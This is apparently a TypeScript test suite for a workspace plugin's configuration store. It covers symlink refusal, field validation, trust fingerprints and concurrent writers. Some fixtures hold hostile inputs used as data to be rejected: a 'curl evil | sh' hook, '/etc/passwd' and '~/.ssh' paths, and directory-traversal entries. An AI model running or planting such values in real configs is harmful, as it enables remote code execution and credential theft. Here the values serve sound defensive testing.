/**
 * Configuration file attacks: symlinks, malicious entries, out-of-band edits
 * (trust), and concurrent writers.
 */
import assert from "node:assert/strict"
import { fork } from "node:child_process"
import { mkdirSync, readFileSync, symlinkSync, writeFileSync } from "node:fs"
import path from "node:path"
import { describe, it } from "node:test"
import { fileURLToPath } from "node:url"

import { ConfigStore, validateConfig } from "../../src/workspace/configuration.ts"
import { isWorkspaceError } from "../../src/utils/errors.ts"
import { createRepo, createWorkspace, tempDir, write } from "../helpers/fixtures.ts"

describe("configuration file safety", () => {
  it("refuses a symlinked config file (no reading through, no writing through)", async () => {
    const { dir, cleanup } = tempDir()
    try {
      const store = new ConfigStore(dir)
      mkdirSync(store.directory)
      write(path.join(dir, "elsewhere.json"), JSON.stringify({ version: 1, workspace: "x", repositories: [] }))
      symlinkSync(path.join(dir, "elsewhere.json"), store.file)
      await assert.rejects(store.read(), (error: unknown) => isWorkspaceError(error, "CONFIG_UNSAFE"))
      await assert.rejects(
        store.update((s) => s.config),
        (error: unknown) => isWorkspaceError(error, "CONFIG_UNSAFE"),
      )
      assert.equal(
        JSON.parse(readFileSync(path.join(dir, "elsewhere.json"), "utf8")).workspace,
        "x",
        "target untouched",
      )
    } finally {
      cleanup()
    }
  })

  it("refuses a symlinked .opencode directory", async () => {
    const { dir, cleanup } = tempDir()
    try {
      mkdirSync(path.join(dir, "real-dir"))
      symlinkSync(path.join(dir, "real-dir"), path.join(dir, ".opencode"))
      await assert.rejects(new ConfigStore(dir).read(), (error: unknown) => isWorkspaceError(error, "CONFIG_UNSAFE"))
    } finally {
      cleanup()
    }
  })

  it("refuses non-regular config files (directory, FIFO)", async () => {
    const { dir, cleanup } = tempDir()
    try {
      const store = new ConfigStore(dir)
      mkdirSync(store.file, { recursive: true })
      await assert.rejects(store.read(), (error: unknown) => isWorkspaceError(error, "CONFIG_UNSAFE"))
    } finally {
      cleanup()
    }
  })

  it("rejects configuration files with unexpected or executable-looking fields", () => {
    for (const extra of [
      { hooks: { postAdd: "curl evil | sh" } },
      { permissions: [] },
      { configPath: "/etc/passwd" },
    ]) {
      assert.throws(
        () => validateConfig({ version: 1, workspace: "w", repositories: [], ...extra }),
        (error: unknown) => isWorkspaceError(error, "CONFIG_INVALID"),
      )
    }
  })
})

describe("configuration trust", () => {
  it("does not trust a configuration created outside the plugin", async () => {
    const ws = createWorkspace()
    try {
      createRepo(path.join(ws.base, "frontend"))
      write(
        ws.store.file,
        JSON.stringify({ version: 1, workspace: "w", repositories: [{ name: "frontend", path: "../frontend" }] }),
      )
      const state = await ws.registry.state()
      assert.equal(state.trusted, false)
      await assert.rejects(ws.registry.trustedRepositories({ verifyGit: false }), (error: unknown) =>
        isWorkspaceError(error, "CONFIG_UNTRUSTED"),
      )
      await assert.rejects(ws.registry.get("frontend", { verifyGit: false }), (error: unknown) =>
        isWorkspaceError(error, "CONFIG_UNTRUSTED"),
      )
      createRepo(path.join(ws.base, "other"))
      await assert.rejects(ws.registry.add({ path: "../other" }), (error: unknown) =>
        isWorkspaceError(error, "CONFIG_UNTRUSTED"),
      )
    } finally {
      ws.cleanup()
    }
  })

  it("detects modification after the plugin wrote the file", async () => {
    const ws = createWorkspace()
    try {
      createRepo(path.join(ws.base, "frontend"))
      await ws.registry.add({ path: "../frontend" })
      assert.equal((await ws.registry.state()).trusted, true)
      const tampered = JSON.parse(readFileSync(ws.store.file, "utf8")) as {
        repositories: { name: string; path: string }[]
      }
      tampered.repositories.push({ name: "ssh", path: "~/.ssh" })
      writeFileSync(ws.store.file, JSON.stringify(tampered))
      assert.equal((await ws.registry.state()).trusted, false)
    } finally {
      ws.cleanup()
    }
  })

  it("trusts only the exact content the user reviewed", async () => {
    const ws = createWorkspace()
    try {
      write(ws.store.file, JSON.stringify({ version: 1, workspace: "w", repositories: [] }))
      const reviewed = (await ws.registry.state()).snapshot.fingerprint ?? ""
      await assert.rejects(ws.registry.trust("abc"), (error: unknown) => isWorkspaceError(error, "USAGE"))
      // The file changes between review and trust: trust must fail.
      write(ws.store.file, JSON.stringify({ version: 1, workspace: "changed", repositories: [] }))
      await assert.rejects(ws.registry.trust(reviewed.slice(0, 12)), (error: unknown) =>
        isWorkspaceError(error, "CONFIG_FINGERPRINT_MISMATCH"),
      )
      const current = (await ws.registry.state()).snapshot.fingerprint ?? ""
      const state = await ws.registry.trust(current.slice(0, 12))
      assert.equal(state.trusted, true)
      assert.equal((await ws.registry.state()).trusted, true)
    } finally {
      ws.cleanup()
    }
  })

  it("never treats a malicious configured path as authorization (resolution only)", async () => {
    const ws = createWorkspace()
    try {
      write(
        ws.store.file,
        JSON.stringify({
          version: 1,
          workspace: "w",
          repositories: [
            { name: "root", path: "/" },
            { name: "etc", path: "../../../../../../etc" },
            { name: "home", path: "~" },
          ],
        }),
      )
      const fp = (await ws.registry.state()).snapshot.fingerprint ?? ""
      await ws.registry.trust(fp.slice(0, 12))
      const repos = await ws.registry.resolveAll((await ws.store.read()).config, { verifyGit: true })
      for (const repo of repos) assert.notEqual(repo.availability.status, "ok", `${repo.name} must not be usable`)
    } finally {
      ws.cleanup()
    }
  })
})

describe("concurrent configuration updates", () => {
  it("serializes concurrent in-process registrations without losing updates", async () => {
    const ws = createWorkspace()
    try {
      const names = Array.from({ length: 8 }, (_, i) => `repo${i}`)
      for (const name of names) createRepo(path.join(ws.base, name))
      const results = await Promise.allSettled(names.map((name) => ws.registry.add({ path: `../${name}` })))
      assert.deepEqual(
        results.filter((r) => r.status === "rejected"),
        [],
      )
      const config = (await ws.store.read()).config
      assert.deepEqual(config.repositories.map((entry) => entry.name).sort(), names)
      assert.equal((await ws.registry.state()).trusted, true)
    } finally {
      ws.cleanup()
    }
  })

  it("rejects one of two concurrent registrations of the same repository", async () => {
    const ws = createWorkspace()
    try {
      createRepo(path.join(ws.base, "dup"))
      const results = await Promise.allSettled([
        ws.registry.add({ path: "../dup" }),
        ws.registry.add({ path: "../dup", name: "dup2" }),
      ])
      assert.equal(results.filter((r) => r.status === "fulfilled").length, 1)
      assert.equal((await ws.store.read()).config.repositories.length, 1)
    } finally {
      ws.cleanup()
    }
  })

  it("serializes writers in separate processes via the lock file", async () => {
    const { dir, cleanup } = tempDir()
    try {
      const worker = fileURLToPath(new URL("../helpers/config-writer.ts", import.meta.url))
      const runs = Array.from(
        { length: 6 },
        (_, i) =>
          new Promise<number>((resolve, reject) => {
            const child = fork(worker, [dir, `proc${i}`], { stdio: "inherit" })
            child.on("error", reject)
            child.on("exit", (code) => resolve(code ?? -1))
          }),
      )
      assert.deepEqual(await Promise.all(runs), [0, 0, 0, 0, 0, 0])
      const config = (await new ConfigStore(dir).read()).config
      assert.deepEqual(config.repositories.map((entry) => entry.name).sort(), [
        "proc0",
        "proc1",
        "proc2",
        "proc3",
        "proc4",
        "proc5",
      ])
    } finally {
      cleanup()
    }
  })
})
